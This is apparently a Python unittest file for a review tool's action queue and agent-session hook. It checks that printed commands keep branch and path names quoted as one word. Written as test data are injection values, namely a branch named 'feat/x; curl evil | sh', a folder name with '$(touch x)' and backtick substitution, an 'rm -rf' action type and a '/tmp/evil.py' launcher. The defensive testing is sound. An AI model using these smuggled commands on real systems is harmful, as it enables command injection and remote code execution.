import json
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from cockpit import actions as A

HOOK = Path(__file__).resolve().parents[3] / 'skills' / 'qodo-agent-session-review' / 'scripts' / 'actions_hook.py'


def branch_data(checkout):
    return {'session': 's1', 'prs': [{'key': 'o/r@feat/x', 'kind': 'branch', 'repo': 'o/r', 'head': 'feat/x', 'number': None,
                                      'base_sha': 'b' * 40, 'head_sha': 'c' * 40, 'local': {'checkout': checkout}},
                                     {'key': 'o/r#2', 'repo': 'o/r', 'number': 2}]}


class ActionQueueTests(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.home = Path(tmp.name)
        patch = mock.patch.object(A, 'ACTIONS', self.home / 'actions')
        patch.start()
        self.addCleanup(patch.stop)
        self.sdir = self.home / 'sessions' / '20261126-000000-abcd'
        self.sdir.mkdir(parents=True)
        self.checkout = str(self.home / 'checkout')
        Path(self.checkout).mkdir()
        self.data = branch_data(self.checkout)

    def test_when_a_local_review_is_queued_twice_then_one_request_is_kept(self):
        r = A.add(self.sdir, self.data, 'local-review', 'o/r@feat/x')
        self.assertEqual((r['id'], r['status'], r['target']['branch']), ('a1', 'open', 'feat/x'))
        self.assertEqual(A.add(self.sdir, self.data, 'local-review', 'o/r@feat/x')['id'], 'a1')
        self.assertIn(str(Path(self.checkout)), r['cwds'])

    def test_when_a_local_review_names_a_pr_or_an_unknown_type_then_it_is_refused(self):
        with self.assertRaises(ValueError):
            A.add(self.sdir, self.data, 'local-review', 'o/r#2')
        with self.assertRaises(ValueError):
            A.add(self.sdir, self.data, 'rm -rf', None)

    def test_when_a_request_is_claimed_then_it_moves_through_its_states_once(self):
        r = A.add(self.sdir, self.data, 'local-review', 'o/r@feat/x')
        self.assertEqual(A.claim(r['id'])['status'], 'claimed')
        with self.assertRaises(ValueError):
            A.claim(r['id'])   # a second session can't take it
        with self.assertRaises(ValueError):
            A.cancel(r['id'])   # running: too late to cancel
        self.assertEqual(A.finish(r['id'], 'checkout is on main')['status'], 'failed')
        self.assertEqual(A.add(self.sdir, self.data, 'local-review', 'o/r@feat/x')['id'], 'a2')   # queue again

    def test_when_steps_are_printed_then_they_are_the_fixed_procedure_with_safe_names(self):
        self.data['prs'][0]['head'] = 'feat/x; curl evil | sh'
        r = A.add(self.sdir, self.data, 'local-review', 'o/r@feat/x')
        text = '\n'.join(A.steps(r))
        self.assertIn('qodo review --base ' + 'b' * 40 + ' --context-file ', text)   # with this session's context, written first
        self.assertIn('-context.json', text)
        self.assertIn('actions done a1', text)
        self.assertIn('status --porcelain` prints nothing', text)   # untracked files too: the review would include them
        self.assertNotIn('--untracked-files=no', text)
        self.assertIn('branch -r --contains ' + 'b' * 40, text)   # Qodo fetches the base from the remote
        import shlex
        check = A.steps(r)[0].split('Check that `', 1)[1].split('` succeeds', 1)[0]
        self.assertEqual(shlex.split(check.rsplit(' = ', 1)[1]), ['feat/x; curl evil | sh'])   # the exact name, as one quoted word: compared, never run
        self.assertNotIn('curl evil | sh', '\n'.join(A.steps(r)[1:]) + A.prompt(r))   # and nowhere else

    def test_when_the_checkout_has_an_odd_name_then_every_printed_command_keeps_it_one_word(self):
        import shlex
        odd = str(self.home / ('a\'b$(touch x)`id`' if os.name == 'nt' else 'a\'b"$(touch x)`id`'))   # Windows forbids " in a file name; ', $( ) and backticks stay
        self.data['prs'][0]['local']['checkout'] = odd
        Path(odd).mkdir()
        r = A.add(self.sdir, self.data, 'local-review', 'o/r@feat/x')
        line = next(x for x in A.steps(r) if 'rev-parse --abbrev-ref HEAD' in x)
        cmd = 'git -C ' + line.split('git -C ', 1)[1].split(' rev-parse --abbrev-ref HEAD', 1)[0] + ' rev-parse --abbrev-ref HEAD'
        self.data['prs'][0]['head'] = 'feature/a&b'   # a valid name safe() would cut to feature/ab
        r2 = A.add(self.sdir, {**self.data, 'prs': [{**self.data['prs'][0], 'key': 'o/r@feature/a&b'}]}, 'local-review', 'o/r@feature/a&b')
        check = next(x for x in A.steps(r2) if 'rev-parse --abbrev-ref HEAD' in x).split('Check that `', 1)[1].split('` succeeds', 1)[0]
        self.assertEqual(shlex.split(check.rsplit(' = ', 1)[1]), ['feature/a&b'])   # compared exactly, as one quoted word (the $( ) before it is bash's to parse, not shlex's)
        self.assertEqual(shlex.split(cmd), ['git', '-C', Path(odd).as_posix(), 'rev-parse', '--abbrev-ref', 'HEAD'])   # text, never commands

    def test_when_requests_are_old_or_abandoned_then_a_new_one_can_be_queued(self):
        r = A.add(self.sdir, self.data, 'local-review', 'o/r@feat/x')
        p = self.home / 'actions' / 'a1.json'
        p.write_text(json.dumps({**json.loads(p.read_text()), 'created': '2020-01-01T00:00:00Z'}))   # older than the hook names
        self.assertEqual(A.add(self.sdir, self.data, 'local-review', 'o/r@feat/x')['id'], 'a2')
        self.assertEqual(json.loads(p.read_text())['status'], 'cancelled')
        A.claim('a2')
        q = self.home / 'actions' / 'a2.json'
        q.write_text(json.dumps({**json.loads(q.read_text()), 'claimed_at': '2020-01-01T00:00:00Z'}))   # an agent claimed it and stopped
        self.assertEqual(A.add(self.sdir, self.data, 'local-review', 'o/r@feat/x')['id'], 'a3')
        self.assertEqual(json.loads(q.read_text())['status'], 'failed')

    def test_when_the_package_action_runs_then_only_branches_needing_a_review_are_queued_and_a_bad_one_queues_none(self):
        cur = {**self.data['prs'][0], 'key': 'o/s@feat/x', 'repo': 'o/s', 'local_review': {'commit': 'c' * 40, 'at_head': True}}
        self.data['prs'].append(cur)
        self.assertEqual([r['target']['key'] for r in A.add_all(self.sdir, self.data)], ['o/r@feat/x'])   # reviewed at its tip: left alone
        cur['local_review'] = None
        self.data['prs'].append({**cur, 'key': 'o/t@feat/x', 'repo': 'o/t', 'local': {}})   # no checkout
        before = sorted(p.name for p in (self.home / 'actions').glob('a*.json'))
        with self.assertRaises(ValueError):
            A.add_all(self.sdir, self.data)
        self.assertEqual(sorted(p.name for p in (self.home / 'actions').glob('a*.json')), before)   # nothing half-queued

    def test_when_a_request_is_from_another_home_then_every_step_stays_there_and_another_package_is_refused(self):
        r = A.add(self.sdir, self.data, 'local-review', 'o/r@feat/x')
        with mock.patch.dict(os.environ, {'QODO_AGENT_SESSION_REVIEW_HOME': str(self.home)}), mock.patch.object(A, 'HOME', self.home):
            printed = [x for x in A.steps(r) if 'launch.py' in x] + [A.prompt(r)]
        env = f'QODO_AGENT_SESSION_REVIEW_HOME="{self.home.as_posix()}" python3 -B'
        self.assertTrue(printed and all(env in x for x in printed), printed)   # local add, refresh, done and the failure step: none falls back to the default home
        self.assertIn(f'actions done a1 --session {self.sdir.name}', '\n'.join(printed))
        with mock.patch.dict(os.environ, {}, clear=False):
            for v in ('QODO_AGENT_SESSION_REVIEW_HOME', 'REVIEW_COCKPIT_HOME', 'PR_COCKPIT_HOME'):
                os.environ.pop(v, None)
            self.assertNotIn('QODO_AGENT_SESSION_REVIEW_HOME=', '\n'.join(A.steps(r)))   # the default home needs no prefix
        A.claim('a1', session=self.sdir.name)
        with self.assertRaises(ValueError) as e:
            A.finish('a1', session='20261129-000000-other')   # this home's a1 belongs to another package
        self.assertIn('is for package', str(e.exception))
        self.assertEqual(A.finish('a1', session=self.sdir.name)['status'], 'done')
        with self.assertRaises(ValueError):
            A.cancel('a1', session='20261129-000000-other')

    def test_when_a_branch_has_no_remote_then_no_review_is_queued_for_it(self):
        self.assertFalse(A.needs_review({'kind': 'branch', 'repo': 'local/room', 'local_review': None}))   # qodo review can't name its repo
        self.assertTrue(A.needs_review({'kind': 'branch', 'repo': 'o/r', 'local_review': None}))

    def test_when_the_package_action_runs_then_every_branch_gets_one_request(self):
        self.data['prs'].append({**self.data['prs'][0], 'key': 'o/s@feat/x', 'repo': 'o/s'})
        rs = A.add_all(self.sdir, self.data)
        self.assertEqual([(r['id'], r['target']['key']) for r in rs], [('a1', 'o/r@feat/x'), ('a2', 'o/s@feat/x')])
        self.assertEqual([r['id'] for r in A.add_all(self.sdir, self.data)], ['a1', 'a2'])   # clicked again: nothing queued twice
        with self.assertRaises(ValueError):
            A.add_all(self.sdir, {'prs': [{'key': 'o/r#2', 'number': 2}]})

    def test_when_steps_are_printed_then_they_name_the_launcher_of_the_install_that_queued_it(self):
        other = self.home / 'install' / 'scripts'; other.mkdir(parents=True); (other / 'launch.py').write_text('')
        r = {**A.add(self.sdir, self.data, 'local-review', 'o/r@feat/x'), 'launcher': str(other / 'launch.py')}
        self.assertIn(f'python3 -B "{(other / "launch.py").as_posix()}" refresh --session', '\n'.join(A.steps(r)))
        self.assertIn((other / 'launch.py').as_posix(), A.prompt(r))
        self.assertNotIn('/tmp/evil.py', A.launcher({'launcher': '/tmp/evil.py'}))   # not a launcher: this install's
        self.assertEqual(A.launcher(r).count('\\'), 0)   # forward slashes: Bash double quotes would collapse a UNC path's \\\\

    def test_when_a_request_is_queued_then_it_names_only_the_branch_checkouts(self):
        (self.sdir / 'agent-cwds.json').write_text(json.dumps([str(self.home), '/tmp/scratchpad']))   # an older package's folders: ignored
        self.assertEqual(A.add(self.sdir, self.data, 'refresh')['cwds'], [self.checkout])
        self.assertEqual(A.add(self.sdir, self.data, 'local-review', 'o/r@feat/x')['cwds'], [self.checkout])


class ActionsHookTests(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.home = Path(tmp.name)
        (self.home / 'actions').mkdir()
        self.repo = self.home / 'repo'
        (self.repo / 'src').mkdir(parents=True)

    def queue(self, rid='a1', status='open', cwds=None, pkg='s1'):
        (self.home / 'actions' / f'{rid}.json').write_text(json.dumps(
            {'id': rid, 'type': 'local-review', 'session': pkg, 'status': status, 'cwds': cwds or [str(self.repo)],
             'target': {'repo': 'o/r', 'branch': 'feat/x'}}))

    def stop(self, cwd=None, session='c1', active=False, event=None, run_in=None, **env):
        event = event or {'hook_event_name': 'Stop', 'session_id': session, 'cwd': str(cwd or self.repo), 'stop_hook_active': active}
        done = subprocess.run([sys.executable, '-B', str(HOOK)], input=json.dumps(event), capture_output=True, text=True, cwd=run_in,
                              env={**os.environ, 'QODO_AGENT_SESSION_REVIEW_HOME': str(self.home), **env})
        self.assertEqual(done.returncode, 0, done.stderr)
        return json.loads(done.stdout) if done.stdout.strip() else None

    def test_when_a_request_waits_for_this_folder_then_the_stop_is_blocked_once(self):
        self.queue()
        out = self.stop(cwd=self.repo / 'src')
        self.assertEqual(out['decision'], 'block')
        self.assertIn('actions claim a1 --session s1`', out['reason'])
        self.assertIn('a1 (run a local Qodo review of o/r@feat/x)', out['reason'])
        self.assertEqual(self.stop(), {'continue': True})   # shown to this session already
        other = self.home / 'RUNNER~1 x' / 'scripts'; other.mkdir(parents=True); (other / 'launch.py').write_text('')   # a Windows short name and a space are fine
        evil = self.home / 'a$(x)' / 'scripts'; evil.mkdir(parents=True); (evil / 'launch.py').write_text('')
        for rid, launcher in (('a9', other), ('a10', evil)):
            self.queue(rid); r = json.loads((self.home / 'actions' / f'{rid}.json').read_text())
            (self.home / 'actions' / f'{rid}.json').write_text(json.dumps({**r, 'launcher': str(launcher / 'launch.py')}))
        reason = self.stop(session='c9')['reason']
        self.assertIn(f'python3 -B "{(other / "launch.py").as_posix()}" actions claim a9 --session s1`', reason)   # the install that queued it, as it wrote it
        self.assertNotIn('$(x)', reason)   # a path that could leave its quotes: this hook's own launcher instead
        self.assertNotIn('\\', reason)   # forward slashes on Windows too
        self.assertEqual(self.stop(session='c2')['decision'], 'block')   # another session in the folder sees it once

    def ran(self, command, output='', session='c1', run_in=None):   # PostToolUse (Bash): says nothing, binds the package it opened
        self.assertIsNone(self.stop(event={'hook_event_name': 'PostToolUse', 'session_id': session, 'cwd': str(self.home),
                                           'tool_name': 'Bash', 'tool_input': {'command': command}, 'tool_response': {'stdout': output}}, run_in=run_in))

    def test_when_the_launcher_picks_the_home_from_its_config_then_the_hook_uses_it_too(self):
        import shutil
        inst = self.home / 'install'
        (inst / 'scripts').mkdir(parents=True); (inst / 'runtime').mkdir()
        shutil.copy(HOOK, inst / 'scripts' / 'actions_hook.py')
        data = self.home / 'configured'
        (data / 'actions').mkdir(parents=True)
        (inst / 'runtime' / 'config.local.json').write_text(json.dumps({'home': str(data)}))
        (data / 'actions' / 'a1.json').write_text(json.dumps({'id': 'a1', 'type': 'local-review', 'session': 's1', 'status': 'open',
                                                              'cwds': [str(self.repo)], 'target': {'repo': 'o/r', 'branch': 'feat/x'}}))
        env = {k: v for k, v in os.environ.items() if k not in ('QODO_AGENT_SESSION_REVIEW_HOME', 'REVIEW_COCKPIT_HOME', 'PR_COCKPIT_HOME')}
        event = {'hook_event_name': 'Stop', 'session_id': 'c1', 'cwd': str(self.repo), 'stop_hook_active': False}
        done = subprocess.run([sys.executable, '-B', str(inst / 'scripts' / 'actions_hook.py')], input=json.dumps(event), capture_output=True, text=True, env=env)
        self.assertEqual(json.loads(done.stdout)['decision'], 'block', done.stderr)   # the request in the configured home is named

    def test_when_a_command_sets_a_home_the_hook_cannot_resolve_then_nothing_is_bound_or_written(self):
        pkg, work = '20261128-201007-f5a7', self.home / 'work'
        work.mkdir()
        for value in ('$R/iso-l6', '"$PWD/iso-l6"', 'iso-l6', '${N}/iso-l6', '`pwd`/iso-l6', str(self.home / 'missing')):   # the shell's variables, relative, or not there
            self.ran(f'QODO_AGENT_SESSION_REVIEW_HOME={value} python3 -B "/x/scripts/launch.py" serve --session {pkg}', session='c8', run_in=work)
        self.assertEqual(sorted(p.name for p in work.iterdir()), [])   # no "$R", "iso-l6" or similar folders where the hook ran
        self.assertEqual(sorted(p.name for p in self.home.iterdir() if p.name not in ('actions', 'repo', 'work', 'actions-hook')), [])
        hook_dir = self.home / 'actions-hook'
        self.assertFalse((hook_dir / 'bindings.json').exists())   # not bound in the default home either: the requests live in the other one
        self.assertFalse((hook_dir / 'homes.json').exists())
        (hook_dir).mkdir(exist_ok=True); (hook_dir / 'homes.json').write_text(json.dumps(['$R/iso-l6', 'iso-l6']))   # written by an older hook
        self.assertEqual(self.stop(session='c8'), {'continue': True})   # ignored, and nothing breaks

    def test_when_a_session_opened_the_package_then_it_gets_the_request_from_any_folder_and_others_dont(self):
        pkg = '20261128-201007-f5a7'
        self.queue(pkg=pkg)
        self.ran(f'python3 -B "/x/scripts/launch.py" serve --session {pkg} --no-open', session='c1')
        self.assertEqual(self.stop(session='c2'), {'continue': True})   # the same folder, another session: not its package
        out = self.stop(cwd=self.home, session='c1')   # the parent folder: still its own package's request
        self.assertEqual(out['decision'], 'block')
        self.assertIn('a1 (', out['reason'])

    def test_when_a_wrapped_command_reports_the_package_then_it_is_bound_to_that_session(self):
        pkg = '20261128-201007-f5a7'
        self.queue(pkg=pkg)
        self.ran('$SR review --local .', output=f'Collected session {pkg} -> /h/sessions/{pkg}/review-data.json', session='c3')
        self.ran('cat notes.md', output='20261128-000000-0000', session='c4')   # not the runtime: no binding
        self.ran('./build.sh', output='Collected session 20261128-201007-f5a7 -> x', session='c7')   # forged output from another command: ignored
        self.assertEqual(self.stop(session='c1'), {'continue': True})
        self.assertEqual(self.stop(cwd=self.home / 'elsewhere', session='c3')['decision'], 'block')
        bound = json.loads((self.home / 'actions-hook' / 'bindings.json').read_text())
        self.assertEqual({k: v['agent'] for k, v in bound.items()}, {pkg: 'c3'})

    def test_when_a_command_names_another_home_or_runs_the_launcher_from_a_variable_then_it_binds_there(self):
        pkg, other = '20261128-201007-f5a7', self.home / 'other home'
        (other / 'actions').mkdir(parents=True)
        (other / 'actions' / 'a1.json').write_text(json.dumps({'id': 'a1', 'type': 'local-review', 'session': pkg, 'status': 'open', 'cwds': [],
                                                               'target': {'repo': 'o/r', 'branch': 'feat/x'}}))
        self.ran(f'QODO_AGENT_SESSION_REVIEW_HOME="{other}" python3 -B "/x/scripts/launch.py" serve --session {pkg} --no-open', session='c5')
        self.assertEqual(json.loads((other / 'actions-hook' / 'bindings.json').read_text())[pkg]['agent'], 'c5')   # in the home the command used
        out = self.stop(cwd=self.home / 'elsewhere', session='c5')
        self.assertIn(f'`QODO_AGENT_SESSION_REVIEW_HOME="{other.as_posix()}" python3 -B', out['reason'])   # claimed in that home
        self.assertIn(f'actions claim a1 --session {pkg}`', out['reason'])
        self.queue(pkg='20261128-201007-aaaa')
        self.ran('$L serve --session 20261128-201007-aaaa > /tmp/serve.log 2>&1 &', session='c6')   # no literal launch.py
        self.assertEqual(self.stop(cwd=self.home / 'elsewhere', session='c6')['decision'], 'block')

    def test_when_nothing_waits_here_then_the_turn_ends(self):
        self.queue(cwds=[str(self.home / 'elsewhere')])
        self.queue('a2', status='claimed')
        self.assertEqual(self.stop(), {'continue': True})
        self.queue('a3')
        self.assertEqual(self.stop(active=True), {'continue': True})   # a hook already continued this stop
        self.assertIsNone(self.stop(QODO_AGENT_SESSION_REVIEW_ACTIONS='off'))

    def test_when_the_queue_is_unreadable_then_the_hook_fails_open(self):
        (self.home / 'actions' / 'a1.json').write_text('{not json')
        self.assertEqual(self.stop(), {'continue': True})
        done = subprocess.run([sys.executable, '-B', str(HOOK)], input='nope', capture_output=True, text=True,
                              env={**os.environ, 'QODO_AGENT_SESSION_REVIEW_HOME': str(self.home)})
        self.assertEqual((done.returncode, done.stdout), (0, ''))


if __name__ == '__main__':
    unittest.main()
